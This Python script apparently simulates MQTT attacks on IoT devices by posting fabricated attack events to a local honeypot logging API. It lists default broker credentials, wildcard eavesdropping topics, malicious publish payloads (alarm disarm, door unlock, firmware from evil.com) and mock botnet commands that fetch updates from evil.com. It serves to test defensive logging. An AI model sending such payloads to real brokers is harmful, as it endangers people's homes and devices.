#!/usr/bin/env python3
"""
MQTT Honeypot Attack Demo
=========================
Demonstrates MQTT protocol attacks targeting IoT devices.
"""
import asyncio
import random
import httpx
import argparse

API_URL = "http://localhost:8000"
DEFAULT_PORT = 1883

# MQTT topics attackers subscribe to
SENSITIVE_TOPICS = [
    "#",  # Wildcard - all topics
    "+/+",  # Two-level wildcard
    "$SYS/#",  # System topics
    "home/#",  # Home automation
    "home/+/temperature",
    "home/+/motion",
    "sensor/#",
    "device/#",
    "iot/#",
    "camera/#",
    "alarm/#",
    "lock/#",
    "smartlock/+/status",
    "garage/door/status",
]

# Malicious publish topics
MALICIOUS_TOPICS = [
    ("home/alarm/disarm", "DISARM", "Disabling home alarm"),
    ("home/door/unlock", "OPEN", "Unlocking smart door"),
    ("home/garage/open", "1", "Opening garage door"),
    ("home/thermostat/set", "99", "Setting extreme temperature"),
    ("device/ota/update", "http://evil.com/firmware.bin", "Pushing malicious firmware"),
    ("camera/1/record", "STOP", "Disabling camera recording"),
    ("sprinkler/zone1", "ON,duration=999999", "Flooding yard"),
]

# Credentials for MQTT brokers
MQTT_CREDENTIALS = [
    ("", ""),  # No auth
    ("admin", "admin"),
    ("admin", "public"),
    ("user", "user"),
    ("mosquitto", "mosquitto"),
    ("mqtt", "mqtt"),
    ("guest", "guest"),
    ("iot", "iot"),
    ("test", "test"),
]

FAKE_IPS = [
    "185.220.101.{}",
    "45.227.253.{}",
    "103.152.118.{}",
    "198.51.100.{}",
    "91.240.118.{}",
]


def random_ip():
    return random.choice(FAKE_IPS).format(random.randint(1, 254))


async def log_attack(port: int, source_ip: str, attack_type: str,
                     credentials: tuple = None, command: str = None, payload: str = None):
    """Log attack to API."""
    data = {
        "honeypot_port": port,
        "source_ip": source_ip,
        "source_port": random.randint(30000, 65000),
        "attack_type": attack_type,
        "protocol": "mqtt",
    }
    if credentials and (credentials[0] or credentials[1]):
        data["credentials"] = {"username": credentials[0], "password": credentials[1]}
    if command:
        data["command"] = command
    if payload:
        data["payload"] = payload

    async with httpx.AsyncClient(timeout=5.0) as client:
        response = await client.post(f"{API_URL}/api/attacks/log", json=data)
        return response.status_code == 201


async def demo_broker_scan(port: int):
    """Demonstrate MQTT broker scanning."""
    print(f"\n📡 MQTT Broker Scan Demo (Port {port})")
    print("=" * 50)
    print("Simulating Shodan-style MQTT broker discovery...\n")
    
    # Multiple IPs scanning
    scanner_ips = [random_ip() for _ in range(5)]
    
    for ip in scanner_ips:
        # Connection attempt
        await log_attack(port, ip, "scan")
        print(f"  🔍 {ip:18s} → Probing MQTT broker")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ {len(scanner_ips)} IPs scanned the broker")


async def demo_auth_bypass(port: int, count: int = 10):
    """Demonstrate authentication bypass/brute force."""
    print(f"\n🔐 MQTT Authentication Demo (Port {port})")
    print("=" * 50)
    print("Simulating authentication attempts...\n")
    
    source_ip = random_ip()
    
    for i, creds in enumerate(MQTT_CREDENTIALS[:count], 1):
        user_display = creds[0] if creds[0] else "(empty)"
        pass_display = creds[1] if creds[1] else "(empty)"
        
        if creds == ("", ""):
            attack_type = "connection"  # Anonymous
            await log_attack(port, source_ip, attack_type)
            print(f"  [{i:2d}] Attempting anonymous connection...")
        else:
            attack_type = "brute_force"
            await log_attack(port, source_ip, attack_type, credentials=creds)
            print(f"  [{i:2d}] {source_ip:18s} → {user_display}:{pass_display}")
        
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Sent {count} authentication attempts")


async def demo_topic_subscription(port: int):
    """Demonstrate wildcard topic subscription (eavesdropping)."""
    print(f"\n👂 MQTT Topic Eavesdropping Demo (Port {port})")
    print("=" * 50)
    print("Simulating attacker subscribing to sensitive topics...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Successful connection
    await log_attack(port, source_ip, "connection")
    print("  1️⃣  Connected to broker (no auth required)")
    await asyncio.sleep(0.2)
    
    # Subscribe to topics
    print("\n  2️⃣  Subscribing to topics:")
    for topic in SENSITIVE_TOPICS[:8]:
        await log_attack(port, source_ip, "subscription", command=f"SUBSCRIBE {topic}")
        
        if topic == "#":
            print(f"      📨 SUBSCRIBE {topic:30s} ← ALL MESSAGES!")
        elif topic == "$SYS/#":
            print(f"      📨 SUBSCRIBE {topic:30s} ← System info")
        elif "alarm" in topic or "lock" in topic:
            print(f"      📨 SUBSCRIBE {topic:30s} ← Security!")
        else:
            print(f"      📨 SUBSCRIBE {topic:30s}")
        await asyncio.sleep(0.2)
    
    print(f"\n✅ Subscribed to {len(SENSITIVE_TOPICS[:8])} topics for eavesdropping")


async def demo_malicious_publish(port: int):
    """Demonstrate malicious message publishing."""
    print(f"\n💣 MQTT Malicious Publish Demo (Port {port})")
    print("=" * 50)
    print("Simulating attacker sending malicious commands...\n")
    
    source_ip = random_ip()
    print(f"  Attacker IP: {source_ip}\n")
    
    # Connection
    await log_attack(port, source_ip, "connection")
    print("  Connected to broker\n")
    await asyncio.sleep(0.2)
    
    # Publish malicious messages
    for topic, payload, desc in MALICIOUS_TOPICS:
        await log_attack(port, source_ip, "command_execution", 
                        command=f"PUBLISH {topic}", payload=payload)
        print(f"  🔴 {desc}")
        print(f"     Topic: {topic}")
        print(f"     Payload: {payload}\n")
        await asyncio.sleep(0.3)
    
    print(f"✅ Published {len(MALICIOUS_TOPICS)} malicious messages")


async def demo_iot_botnet(port: int):
    """Demonstrate IoT botnet command and control."""
    print(f"\n🤖 MQTT Botnet C2 Demo (Port {port})")
    print("=" * 50)
    print("Simulating MQTT-based botnet command & control...\n")
    
    c2_ip = random_ip()
    print(f"  C2 Server IP: {c2_ip}\n")
    
    # C2 subscribes to bot responses
    await log_attack(port, c2_ip, "subscription", command="SUBSCRIBE botnet/responses/#")
    print("  1️⃣  C2 subscribed to botnet/responses/#")
    await asyncio.sleep(0.2)
    
    # C2 sends commands to bots
    botnet_commands = [
        ("botnet/cmd/all", "SCAN 192.168.0.0/16 22,23,80", "Scan internal network"),
        ("botnet/cmd/all", "DDoS target.com 443 60", "Launch DDoS attack"),
        ("botnet/cmd/all", "UPDATE http://evil.com/newbot.bin", "Push bot update"),
        ("botnet/cmd/group1", "SPREAD telnet", "Spread via Telnet"),
        ("botnet/cmd/all", "REPORT", "Request status report"),
    ]
    
    print("\n  2️⃣  C2 sending commands to botnet:")
    for topic, payload, desc in botnet_commands:
        await log_attack(port, c2_ip, "botnet_c2", 
                        command=f"PUBLISH {topic}", payload=payload)
        print(f"\n      🎯 {desc}")
        print(f"         Topic: {topic}")
        print(f"         Command: {payload}")
        await asyncio.sleep(0.3)
    
    print(f"\n✅ Simulated botnet C2 activity")


async def demo_dos_attack(port: int):
    """Demonstrate MQTT DoS attack patterns."""
    print(f"\n⚡ MQTT DoS Attack Demo (Port {port})")
    print("=" * 50)
    print("Simulating denial of service patterns...\n")
    
    source_ip = random_ip()
    
    # Rapid connections
    print("  1️⃣  Rapid connection flood:")
    for i in range(5):
        await log_attack(port, source_ip, "dos_attack", command="CONNECT flood")
        print(f"      Connection #{i+1}")
        await asyncio.sleep(0.1)
    
    # Message flood
    print("\n  2️⃣  Message flood attack:")
    await log_attack(port, source_ip, "dos_attack", 
                    command="PUBLISH flood", payload="X" * 1000)
    print("      Flooding with large messages...")
    await asyncio.sleep(0.2)
    
    # Topic subscription bomb
    print("\n  3️⃣  Subscription bomb:")
    for i in range(5):
        topic = f"dos/topic/{random.randint(1000, 9999)}/{random.randint(1000, 9999)}"
        await log_attack(port, source_ip, "dos_attack", command=f"SUBSCRIBE {topic}")
    print("      Created thousands of subscriptions...")
    
    print(f"\n✅ Demonstrated DoS attack patterns")


async def main():
    parser = argparse.ArgumentParser(description="MQTT Honeypot Attack Demo")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="MQTT honeypot port")
    parser.add_argument("--demo", choices=["scan", "auth", "subscribe", "publish", "botnet", "dos", "all"],
                        default="all", help="Demo type to run")
    parser.add_argument("--count", type=int, default=10, help="Number of auth attempts")
    args = parser.parse_args()

    print("\n" + "=" * 60)
    print("       MQTT HONEYPOT ATTACK DEMONSTRATION")
    print("            (IoT Protocol Attacks)")
    print("=" * 60)
    print(f"Target Port: {args.port}")
    print(f"API: {API_URL}")

    if args.demo in ["scan", "all"]:
        await demo_broker_scan(args.port)

    if args.demo in ["auth", "all"]:
        await demo_auth_bypass(args.port, args.count)

    if args.demo in ["subscribe", "all"]:
        await demo_topic_subscription(args.port)

    if args.demo in ["publish", "all"]:
        await demo_malicious_publish(args.port)

    if args.demo in ["botnet", "all"]:
        await demo_iot_botnet(args.port)

    if args.demo in ["dos", "all"]:
        await demo_dos_attack(args.port)

    print("\n" + "=" * 60)
    print("Demo complete! Check the dashboard for attack logs.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    asyncio.run(main())
